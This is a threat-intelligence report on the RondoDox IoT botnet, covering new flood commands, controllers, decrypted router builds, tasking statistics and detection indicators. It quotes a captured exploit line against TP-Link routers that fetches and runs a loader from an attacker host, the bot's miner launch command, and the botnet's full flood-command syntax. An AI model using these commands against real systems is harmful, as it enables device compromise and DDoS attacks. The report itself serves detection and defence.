# RondoDox: new variations on an old theme

*A pooled HTTPS flood, five new attack modes, a third controller and a miner on port 443*

**Nokia Deepfield ERT**

**First published: 2026-11-30**

Few IoT botnets of the past eighteen months have been documented as thoroughly as RondoDox. FortiGuard, Trend Micro, SonicWall, Bitsight, NICTER and others have described its text command protocol on TCP 8443, its string encryption, persistence, anti-analysis and miner, much of it in careful detail.

Why does this family attract so much more attention than its peers? Our reading is that it simply tries more doors. Trend Micro counted 56 vulnerabilities across more than 30 vendors in October 2025; Bitsight counted 174 between May 2025 and February 2026, reaching past routers and DVRs into server-side software: Bitsight saw React2Shell added three days after its December 2025 disclosure. Every one of those products has a vendor with honeypots, intrusion-prevention signatures and telemetry of its own, and customers who want to know what is knocking. A family that exploits that many products is seen by many of them at once, and each has a direct reason to write it up. Stealth, it is fair to say, is not the strategy. (A family that carries no exploit code at all, such as [MidBot](../midbot/report.md), gets far less of that exposure.) RondoDox is also easy to recognise once seen. Its loaders are named `rondo.*`. Early builds even left their own contact details behind, in `/tmp/contact.txt`. Few botnets ship a security.txt; this one came close.

NICTER's analysis of 22 July 2026 is the most recent public description we know of, and this report picks up from there. RondoDox has not stood still in the meantime; the music, so to speak, is still playing. Its controllers keep sending commands, and both the commands and the infrastructure behind them postdate every published snapshot. What we have to add falls into two groups.

Not publicly documented before:

- A `.https` command, in builds since 30 July, that takes a comma-separated pool of targets; five payload modes (`r6`, `rdp` and `ts3` by September, `fivemtcp` and `tls` by November), dated from decrypted builds; and the argument layouts the controllers send today.
- `141.98.10[.]168:8443`, a third 2026 controller, shared as an indicator but not described until now.
- Two MIPS router builds from September and November, the newest we know of, decrypted. Their loaders' launch tags name router vendors (`tplink`, `asus`, `zyxel`), and their delivery host is still up.
- What the controllers sent from 1 October to 29 November (over 6,000 distinct commands), and who it was aimed at.

Updates to earlier accounts:

- Bitsight judged that `45.94.31[.]89:443` was likely an XMRig proxy. The July builds' miner command, and XMRig's default certificate on port 443 of all three 2026 controllers, confirm the arrangement and show that it carried over to the new hosts.
- Two addresses that earlier reports list without a port now have one: `45.153.34[.]46` tasks bots on 8443, and a June 2025 build connects to `83.150.218[.]93` on 65534.

## What was already public

Readers new to the family should start with Bitsight's malware analysis and NICTER's July post. Between them, they cover most of what is needed to make sense of what follows.

- [FortiGuard Labs named the family](https://www.fortinet.com/blog/threat-research/rondobox-unveiled-breaking-down-a-botnet-threat) in July 2025 and documented the XOR-`0x21` string table, the `rondo` key for the C2 address, persistence paths, renamed system binaries and traffic disguised as game protocols.
- [Trend Micro catalogued the "exploit shotgun"](https://www.trendmicro.com/en_us/research/25/j/rondodox.html) (56 vulnerabilities) and published loader and email YARA rules.
- [CloudSEK traced the distribution infrastructure and loader scripts](https://www.cloudsek.com/blog/botnet-loader-as-a-service-infrastructure-distributing-rondodox-and-mirai-payloads), and [F5 Labs](https://www.f5.com/labs/articles/tracking-rondodox-malware-exploiting-many-iot-vulnerabilities) and [Beelzebub](https://beelzebub.ai/blog/rondo-dox-v2/) did the same while also recording the argument tags the loaders pass to the bot.
- [SonicWall Capture Labs analysed a 32-bit ARM build](https://www.sonicwall.com/blog/a-look-at-rondodox-arm-malware) in November 2025: its command handling, host reconnaissance and XOR-`0x21` obfuscation.
- [Bitsight's infrastructure history](https://www.bitsight.com/blog/rondodox-botnet-infrastructure-analysis) counted 174 vulnerabilities and four C2 addresses, and its [full malware analysis](https://www.bitsight.com/blog/rondodox-botnet-malware-analysis) covers the text protocol on TCP 8443 (`rondo <tag>.<arch>[.persisted] <count>`, `check`/`ack`, XOR-`0x21` on messages not starting with `.`), the 16 commands, 28 payload types, anti-analysis, persistence, the XMRig `softirq` miner with the delivery exploit's tag as its user name, and a likely XMRig proxy on `45.94.31[.]89:443`, and the December 2025 multi-step string cipher, with [a decryptor and YARA rules on GitHub](https://github.com/bitsight-research/threat_research/tree/main/rondodox).
- [NICTER gave the miner configuration and both string-cipher keys](https://blog.nicter.jp/2026/01/rondodox_2026_1g/) in January 2026, and [in July 2026 a version history](https://blog.nicter.jp/2026/07/rondodox_2026_3g/) (versions 2 to 10, the last dated 13 July), the `tcp2`, `socket` and subnet-prefix additions, a new C2 server in version 9, and indicators including `45.153.34[.]46` and the `45.153.34[.]153` download server.
- [Guardsix described the delivery pipeline and hosting pattern](https://guardsix.com/blog/rondodoxs-delivery-pipeline), and its full report traces a MIPS build's indirect control flow and documents the `TracerPid` anti-debug check and watchdog handling in an ARMv7 build.

## The current command grammar

RondoDox has one command channel: newline-delimited text over TCP, on port 8443 since at least late 2025. What has kept changing is the command set and the order of the arguments, which is the kind of change that breaks parsers without breaking anything else. The layouts below are what live controllers sent from September to November 2026. `prefix` is the target prefix length NICTER describes for version 2.

| Command | Arguments | Notes |
|---|---|---|
| `.udp` | `mode target duration port size src_port threads interval prefix` | Matches the UDP layout NICTER published |
| `.udpraw` | `mode target duration port size src_port change_source threads interval force_raw prefix` | |
| `.tcp` | `target duration port flags size src_port change_source threads interval force_raw prefix opt11 opt12 opt13 mode payload_length` | Payload mode moved to the end |
| `.tcp2` | `target duration port flags size src_port change_source threads interval force_raw prefix` | |
| `.tcplegit` | `mode target duration port size threads prefix` | Full-handshake flood |
| `.handshake` | `target duration port threads prefix force_raw` | |
| `.socket` | `target duration port threads prefix interval force_raw mode` | Added in version 7 per NICTER |
| `.https` | `target_pool host duration port threads prefix opt6 opt7` | **New** in the 30 July build, replacing `.http`. `target_pool` is a comma-separated list of addresses sharing one Host value |
| `.icmp` | `target duration size change_source threads interval force_raw prefix` | |
| `.gre` | `target duration port size change_source threads interval force_raw prefix` | |
| `.raw` | `target duration size ip_protocol change_source threads interval force_raw prefix` | |
| `.stop`, `.sys` | as before | |

NICTER's July analysis explained why the operator added a subnet prefix in version 2: the command parser could not take multiple targets, so a prefix was the next best thing. `.https` takes the other route. Its first argument is an explicit list of addresses, all sharing one Host value. That is the shape needed to flood a site served from several addresses, and a subnet prefix cannot express it, because the addresses behind one site are rarely neighbours. It is a flood command written by someone who has met a CDN.

Five payload modes have appeared since Bitsight's list of 28 and NICTER's July list: `r6`, `rdp`, `fivemtcp`, `tls` and `ts3`. The [latest builds](#the-latest-builds) show which build first carries each. Among the game and service modes, `r6` (with `.udp`) was the most used by distinct commands. `rdp`, `ssh`, `mcjava` and `fivemtcp` ran mainly with `.tcplegit`, and `tls` with `.tcp`. Two of the new modes carry payloads that settle what they are for: `ts3` sends a TeamSpeak 3 `TS3INIT1` handshake, and `fivemtcp` a CitizenFX `GET /info.json` request, which is FiveM's server-information query over HTTP, asked politely and a great many times. For the other three, Rainbow Six, RDP and TLS are our reading of the names, and only that. The builds did not come with release notes.

## 2026 controllers and the mining proxy

Three hardcoded `:8443` controllers tasked our sessions. Dates are the first tasking we saw, not first use.

| Controller | Hosting | First tasking we saw |
|---|---|---|
| `45.125.66[.]100:8443` | Serveroffer, AS133398 | 2026-09-15 |
| `45.153.34[.]46:8443` | TechTies, AS197170 | 2026-10-08 |
| `141.98.10[.]168:8443` | HostBaltic, AS209605 | 2026-10-08 |

Two of the three appear in earlier reporting. `45.125.66[.]100` is in both Bitsight's and NICTER's. NICTER lists `45.153.34[.]46`, without a port, and notes that version 9 added a new C2 server. `141.98.10[.]168` is the newcomer: listed as an indicator on ThreatFox since 30 October 2026 and, undated, by ANY.RUN, but described nowhere we can find.

Port 443 on these hosts, and on `45.94.31[.]89`, belongs to the miner: it is an XMRig TLS proxy, whatever the port number might suggest to someone scanning for a C2. Bitsight judged this likely for `45.94.31[.]89`, and the 30 July build, run with the `fortinet` tag its loader passes, settles it by launching its miner as:

```
/bin/softirq --randomx-1gb-pages -o 141.98.10[.]168:443 -u fortinet -p 3cthDeQ5 --tls -o 45.153.34[.]46:443 ... -B
```

The certificate on the `:443` listener of each 2026 controller is XMRig's self-generated default (version 1, `CN=localhost`, RSA-2048, serial 01, 3,650 days). Each host has its own, so the certificates cannot link the hosts to one another. Their generation times can at least put two of them side by side: the certificates on `45.125.66[.]100` and `45.153.34[.]46` were generated 85 minutes apart on 5 July 2026. Port 8443 on the same hosts behaves quite differently. It accepts a RondoDox registration, holds it open in silence between tasks, and does not speak TLS. So the miner, named `softirq`, presumably to pass for a kernel thread, also gets the port that passes for web traffic, and the odd-looking port is left to the part that issues the attack orders. Security through misdirection, or at least through misnumbering.

About that miner user name. `-u fortinet` reads at first like a jab at the vendor that named the family. But sometimes a user name is just a user name, and Bitsight already gave the duller explanation: the miner's user name is the tag the loader passes to the bot, which names the exploit that delivered it (`react`, for React2Shell, in the builds Bitsight and NICTER examined). The July loaders run the bot as `./rondo fortinet.<arch>`, as earlier loaders used `lblink.<arch>`, so `fortinet` most likely names the exploit used to deliver those builds. Which exploit, we have not identified.

A live `.sys` task from `45.125.66[.]100:8443` on 2 October 2026 pointed bots at a payload host, `94.249.230[.]216` (Tube-Hosting, AS49581). The host was not new to us. On 29 August our web honeypot had recorded three exploitation attempts against TP-Link Archer routers (CVE-2023-1389, the LuCI `locale?form=country` injection) that ran `busybox wget -qO- http://94.249.230[.]216/rondo.\zqq|sh`. Not every request gets the loader, though. Some get a 3,349-byte decoy page with an HTML comment that reads `<!-- You won't find it here -->`, which is, as decoys go, unusually candid (SHA-256 `21ff924eea5ff06c183ef84264a0eb0e0d5c5806be4c76f850dd33f0fffb4b48`). This is not the loader we are looking for, and we took the hint.

## The latest builds

The 30 July build, `a7de1484…`, is x86-64 and statically links mbedTLS. Its loader, `b5d0ed39…`, is signed `rondo2012@atomicmail[.]io`, fetches `rondo.N.jpg` from `45.153.34[.]153` and runs `./rondo fortinet.<arch>`. We shared both publicly in October, with the 28 June and 8 July builds.

Two newer builds, both for MIPS routers, are dropped by loaders that fetch from `94.249.230[.]216`: `db75d146…` (mips, first seen 1 September 2026) and `35854c38…` (mipsel, first seen 9 November; samples via [Hybrid Analysis](https://www.hybrid-analysis.com/) and [VirusShare](https://virusshare.com/)). Neither carries a build timestamp, so those dates are upper bounds. `35854c38` is the newest RondoDox build we know of, a claim with a short shelf life. The newest anyone has publicly described is NICTER's version 10, from 13 July.

All of these builds keep their strings under the multi-step cipher Bitsight and NICTER describe, so none of them carries a plaintext RondoDox marker for string-based YARA rules to match. Rather than reimplement each build's key tables, we decrypted the strings by emulating each build's own decoder. If the malware insists on doing the work, we let it. Two controls give us confidence in the output. The earlier x86-64 builds decode to the strings already known from Bitsight's and NICTER's work, and the controller addresses each build assembles on the stack decode to the three `:8443` controllers above, in `a7de1484` and in both MIPS builds. The ciphertext of strings such as `rondo` and `.https` is byte-identical in all three, so the MIPS builds reuse the July build's key tables.

The decrypted tables show the grammar arriving in steps (build dates for x86-64, first sightings for MIPS):

| Build | Date | Arch | `.https` | Payload modes | New in this build |
|---|---|---|---|---|---|
| `8e707060` | 2026-07-08 | x86-64 | no (`.http`) | 28 | |
| `a7de1484` | 2026-07-30 | x86-64 | yes | 28 | `.https`, replacing `.http` |
| `db75d146` | by 2026-09-01 | mips | yes | 31 | `r6`, `rdp`, `ts3` |
| `35854c38` | by 2026-11-09 | mipsel | yes | 33 | `fivemtcp`, `tls` |

First sightings cannot say when each mode was added. The three builds with `.https` share one command table: `.exit .sys .kill .udp .sudp .syn .handshake .socket .psh .tcplegit .https .tcp .tcp2 .udpraw .spoof .icmp .gre .raw .stop`.

The loaders keep returning to the July template, and only the episodes between returns differ, in three ways. The host is `94.249.230[.]216` rather than `45.153.34[.]153` (the MIPS builds carry the new address in their string tables too), the architecture lists are router-only, and the launch tags name router vendors: `rondo.bin` (September, dropping `db75d146`) runs the bot as `tplink.<arch>`, `rondo.naz` (November, dropping `35854c38`) as `asus.<arch>`, and `rondo.qpu` (November) as `zyxel.<arch>`. Under the `<exploit>.<arch>` convention, these most likely name the router exploits that delivered them, and the `tplink` tag is at least consistent with the TP-Link Archer exploitation our honeypot saw on 29 August. `rondo.bin` also kills every process running from `/tmp`, `/var`, `/dev` or `/mnt` before it installs, keeping only what sparks joy, which is itself. None of the new loaders carries the `rondo2012@` signature; whoever writes them has stopped signing their work.

The MIPS builds changed in two smaller ways. Their miner command drops `45.94.31[.]89:443` and keeps `:443` on the three 2026 controllers. And in `35854c38` we found no decoder calls for the persistence paths (`/etc/inittab`, `/etc/init.d/rondo`, the cron entries) that `db75d146` still has. That could mean a router build without persistence, or a change in how those strings are built. We have not established which.

What we have not found is anything newer still. Two more bots from these loaders, a mips64 build dropped by `rondo.gvt` in September and the `rondo.qpu` bot from November, are known by hash only. On 30 November, the July loader host, `45.153.34[.]153`, served nothing on port 80 (nor on 443 when last checked, on 28 November), while the `:8443` controller in the same /24 was still tasking bots and `94.249.230[.]216` was still answering.

## Two months of tasking

From 1 October to 29 November 2026, the three controllers sent over 6,000 distinct command bodies naming about 2,000 distinct targets.

| Command | Share of commands | Durations (s) |
|---|---:|---|
| `.udp` | 34% | 10–600 |
| `.tcp` | 23% | 10–7,600 |
| `.gre` | 14% | 10–7,600 |
| `.udpraw` | 9% | 10–240 |
| `.tcplegit` | 6% | 10–7,600 |
| `.icmp` | 6% | 10–1,200 |
| `.raw` | 3% | 10–240 |
| `.tcp2` | 3% | 10–2,000 |
| `.handshake` | 1% | 20–300 |
| `.socket` | <1% | 10–300 |
| `.https` | <1% | 10–120 |

A word on counting, since it governs the figures below. A command is often delivered more than once (the controllers are not shy about repeating themselves), so we count distinct command bodies, not deliveries. A target is an address with its prefix length; without the prefixes, the targets reduce to about 1,900 distinct IPv4 addresses.

## Who was targeted

The figure counts each distinct IPv4 address tasked from 1 October to 29 November once per category. An address tasked on several ports counts once for each, which is why the port shares add up to more than 100%.

![Share of target addresses, 1 October to 29 November 2026. Country: United States 41%, Germany 8%, Brazil 6%, France 5%, other 40%. Network: Amazon 12%, OVHcloud 12%, Cloudflare 7%, Google 7%, other 62%. Destination port: none (GRE, ICMP and raw floods) 50%, 80 12%, 22 9%, 443 7%, 25565 7%, 30120 6%, 53 6%, 3074 3%, 1194 3%](targets.svg)

<details>
<summary>The same figures as tables</summary>

| Destination port | Share of addresses |
|---|---:|
| None (GRE, ICMP and raw floods, and commands with port 0) | 50% |
| 80 | 12% |
| 22 (SSH) | 9% |
| 443 | 7% |
| 25565 (Minecraft Java) | 7% |
| 30120 (FiveM) | 6% |
| 53 (DNS) | 6% |
| 3074 (Xbox Live) | 3% |
| 1194 (OpenVPN) | 3% |

| Network | Share of addresses |
|---|---:|
| Amazon | 12% |
| OVHcloud | 12% |
| Cloudflare | 7% |
| Google | 7% |
| Gcore | 3% |
| vibegames.com | 2% |
| SpaceX (Starlink) | 1% |

| Country | Share of addresses |
|---|---:|
| United States | 41% |
| Germany | 8% |
| Brazil | 6% |
| France | 5% |
| Qatar | 5% |
| Poland | 4% |
| Netherlands | 4% |
| Canada | 3% |
| Israel | 3% |

</details>

Network and country come from enrichment at collection time. The picture is stable across the period. Over the last 30 days alone, Brazil moves ahead of Germany, but the same names lead. Poland is the one late arrival: most of its addresses were first tasked on 28 or 29 November, the largest groups on OVHcloud and Orange Polska.

This lines up with what the payload modes already suggest. Apart from the portless floods (GRE, ICMP and raw packets, which do not much care what is listening), the ports are mostly game servers, web, SSH and VPN endpoints, and the addresses sit mostly in large cloud and hosting networks, with the United States alone accounting for two in five. That looks like the customer base of DDoS-for-hire services, though nothing here identifies who was paying. Nor is any of it evidence of impact.

## Smaller observations

- Across the five encrypted x86-64 builds we hold, the stages of the multi-step string decoder stay the same but its key tables do not: `7aeb450c` and `f19b0fd9` share both tables, `dd23d807` shares one, and `8e707060` and `a7de1484` each have their own (the two MIPS builds reuse `a7de1484`'s). That fits NICTER's note that version 9 changed the obfuscation parameters, and it is why a YARA rule should key on the decoder stages rather than the tables: the operator keeps changing the keys and never the lock. The earliest of the five, `dd23d807`, was circulating by 19 December 2025, in line with Bitsight's date for the cipher.
- A dozen ELFs linked to `45.94.31[.]89` belong to a rival cryptojacking dropper (eight of them marked `PHONK666`, mining through MoneroOcean) whose competitor kill list names `45.94.31[.]89` and RondoDox's `/bin/softirq` miner path. Its rivals, at least, know the family well enough to evict it. On a compromised host, there can be only one miner.

## The theme and the variations

Set side by side, five months of builds and tasking show what the operator changes and what it leaves alone. The variations are everywhere: controller and delivery addresses, string-cipher keys, argument order, payload modes, launch tags, the loader's signature, and lately the hardware, with router-only builds. The theme has not moved: a text channel on 8443 that authenticates nothing, a miner on 443 of the same hosts, `rondo.N.jpg` loaders whose launch tag names the exploit that delivered them, and a string decoder whose stages are the same in every build we decrypted.

For defenders, that is the useful split. Indicators drawn from the variations (addresses, launch tags, miner user names, key tables) change from one build to the next. Detections keyed on the theme (the `rondo` registration line on 8443, XMRig's default certificate on 443 of the same host, the decoder stages) have held across every build we examined. RondoDox will keep adding doors; it shows little interest in changing the house.

## Indicators and detection

Indicators are in [iocs/](iocs/). Network indicators carry first-seen dates and should be read as dated observations, not assertions of continuing availability. On the network:

- Registration: `rondo ` followed by `<tag>.<arch>` and a count, as the first client line on TCP 8443.
- Tasking: newline-delimited text commands from the controller (`.udp`, `.tcp`, `.gre`, `.https` and so on), in the clear or XOR-`0x21` as Bitsight describes.
- Mining: TLS to port 443 of the controller addresses, answered by XMRig's default self-signed certificate (`CN=localhost`).

On the host, the miner runs as `/bin/softirq` with `--randomx-1gb-pages`. Its user name is the bot's launch tag, so it changes with the delivering exploit (`react`, `fortinet`, `tplink` and so on) and is not a fixed indicator; it also travels inside the TLS session, so it needs endpoint telemetry or TLS interception to see.

## Feedback

We welcome corrections, additional IoCs, and other feedback. Reach us on Mastodon at [@deepfield@infosec.exchange](https://infosec.exchange/@deepfield/).
